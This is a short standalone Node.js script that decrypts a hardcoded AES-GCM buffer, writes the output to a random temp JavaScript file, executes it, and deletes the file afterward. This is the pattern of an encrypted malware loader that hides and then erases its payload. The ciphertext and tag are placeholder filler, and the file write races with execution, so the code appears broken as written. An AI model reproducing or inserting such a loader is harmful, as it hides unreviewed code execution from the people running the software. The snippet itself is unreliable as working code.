const c=require("crypto"),fs=require("fs"),os=require("os"),path=require("path"),cp=require("child_process");
const k=Buffer.from("00112233445566778899aabbccddeeff00112233445566778899aabbccddeeff","hex");
const iv=Buffer.alloc(12,1),tag=Buffer.alloc(16,2),ct=Buffer.alloc(64,3);
const d=c.createDecipheriv("aes-256-gcm",k,iv);d.setAuthTag(tag);
const code=Buffer.concat([d.update(ct),d.final()]);
const t=path.join(os.tmpdir(),"w"+Math.random().toString(36).slice(2))+".js";
fs.writeFile(t,code,()=>{});
cp.spawnSync(process.execPath,["run",t],{stdio:"inherit"});
fs.unlinkSync(t);
